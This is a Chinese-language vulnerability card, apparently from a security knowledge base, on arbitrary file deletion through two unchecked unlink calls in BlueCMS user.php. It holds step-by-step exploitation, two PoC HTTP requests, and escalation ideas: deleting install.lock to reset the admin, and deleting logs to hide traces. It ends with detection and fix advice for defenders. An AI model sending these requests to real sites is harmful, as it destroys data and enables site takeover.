---
id: web-php-bluecms-user-face-pic3-lit-pic-arbitrary-file-delete
title: BlueCMS user.php 两处 unlink 直接拼接 POST 参数：face_pic3 为空分支与 lit_pic 存在性判断均可删除任意文件
type: scenario
domain: web
path: web/php
technique: post-param-concat-unlink-arbitrary-file-delete
aliases:
- BlueCMS 任意文件删除
- face_pic3 删除
- lit_pic 删除
- unlink 任意文件
- bluecms 删文件
tags:
- php
- file-delete
- arbitrary-file-deletion
- unlink
- cms
- source-audit
- bluecms
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:20:27+08:00'
  notes: 已对照原文与本地图片/Seay 扫描结果核对：face_pic3 与 lit_pic 两处 @unlink(BLUE_ROOT.PPOST) 直拼、lit_pic 前置需 title/link_man/link_phone；删除成功截图来自原文外链图，face_pic3 sink 由扫描结果与正文确认；未执行命令。dedup 推荐 new。
---

## 一句话结论

BlueCMS `user.php` 的会员资料编辑逻辑有两处把 POST 参数直接拼成 `BLUE_ROOT.$_POST[...]` 后 `@unlink()`：`face_pic3`（`face_pic1` 为空时的 else 分支）与 `lit_pic`（`file_exists` 判断后删除）；登录会员即可携带相对路径删除站点任意可写文件，例如上传的 webshell、`install.lock`、配置文件。

## 原理

- **face_pic3**：`act=edit_user_info` 分支中，`if (!empty($face_pic1)) { ... } else { @unlink(BLUE_ROOT.$_POST['face_pic3']); }`。`face_pic3` 只在此处出现，没有任何过滤；不传 `face_pic1`（使其为空）即进入 else，`face_pic3=shell.jpg` 删除根目录下 `shell.jpg`。
- **lit_pic**：会员信息（post）编辑分支中，`if (file_exists(BLUE_ROOT.$_POST['lit_pic'])) { @unlink(BLUE_ROOT.$_POST['lit_pic']); }`，位于缩略图处理逻辑前；`lit_pic` 同样直接来自 POST，仅要求文件存在。该分支前置校验需要 `title`、`link_man`、`link_phone` 等表单字段（原文未给出 act 名称），补齐后 `lit_pic=shell.php` 即删除根目录 shell。
- **共同根因**：`BLUE_ROOT` 是站点根路径，`$_POST` 值既没有 `basename()` 也没有白名单/真实路径校验，`..` 与绝对路径思想可继续向上/向外扩展；`@` 仅抑制错误信息，不阻止删除。删除的目标是「Web 进程有写权限的文件」。
- **危害升级**：删除 `install/install.lock`/`install/install.php` 相关锁文件可让安装程序重新可用，进而重置管理员；删除 `.htaccess` 可解除访问限制；删除配置/缓存文件造成拒绝服务或触发重装；删除安全日志可清理痕迹。

## 触发条件

- 前台会员已登录（两处均在 `user.php` 会员中心逻辑内）。
- 目标文件存在（`lit_pic` 分支用 `file_exists` 判断）且 Web 进程可删除。
- 无需后台权限；`face_pic3` 分支只需要 `act=edit_user_info` 与 `face_pic3` 两个参数。

## 利用步骤

1. 登录会员账号，获取 `BLUE[user_id]`/`PHPSESSID` Cookie。
2. face_pic3 删除：`POST /user.php?act=edit_user_info`，body 只带 `face_pic3=shell.jpg`（不传 `face_pic1`），确认根目录 `shell.jpg` 消失。
3. lit_pic 删除：进入会员「编辑信息」表单，提交 `title`、`link_man`、`link_phone`、`lit_pic=shell.php`（以及表单要求的其它字段），确认 `shell.php` 被删除。
4. 按需删除安装锁/配置文件后访问 `/install/` 验证是否可重装，或删除日志/模板文件验证影响。

## PoC

```http
POST /user.php?act=edit_user_info HTTP/1.1
Host: target
Cookie: BLUE[user_id]=<id>; PHPSESSID=<session>
Content-Type: application/x-www-form-urlencoded

face_pic3=shell.jpg
```

```http
POST /user.php?act=<post编辑分支> HTTP/1.1
Host: target
Cookie: BLUE[user_id]=<id>; PHPSESSID=<session>
Content-Type: application/x-www-form-urlencoded

title=1&link_man=1&link_phone=1&lit_pic=shell.php
```

```text
# 原文验证：本地放 shell.jpg / shell.php，发包后文件被删除
```

## 变体与关联

- 变体：BlueCMS 其他文件（publish.php、admin/article.php、admin/info.php、admin/link.php 等）也有 `@unlink(BLUE_ROOT.$_POST[...])` 形态，原文只验证了 user.php 两处，其余需按提交字段补齐后测试。
- 关联：[[web-php-beescms-admin-ajax-del-pic-traversal-unlink]] 是同类「拼接固定目录 + 未校验 unlink」的后台版本；`web/php` 目录下还有 CmsEasy、wuzhicms、DedeCMS 等多例任意文件删除卡片。
- 边界：目标文件不可写/不存在、`open_basedir` 限制、参数被 `basename`/白名单修复后失效；`lit_pic` 分支依赖完整表单校验，字段缺失时不会走到 `unlink`。

## 检测与防御

- 检测：`user.php` 请求中出现 `face_pic3`、`lit_pic` 并带 `../`、`..\\`、绝对路径或非图片扩展名；关键文件（upload 目录、install 锁、配置、日志）在删除操作后消失。
- 修复：删除前用 `basename()` 取文件名并对照数据库中的上传记录；`realpath()` 归一化后强制校验路径位于 `data/upload/` 内；不要用 POST 直接当路径。
- 加固：上传目录与程序/配置目录分离；Web 进程最小权限；关键文件只读并备份；删除操作记录审计日志。
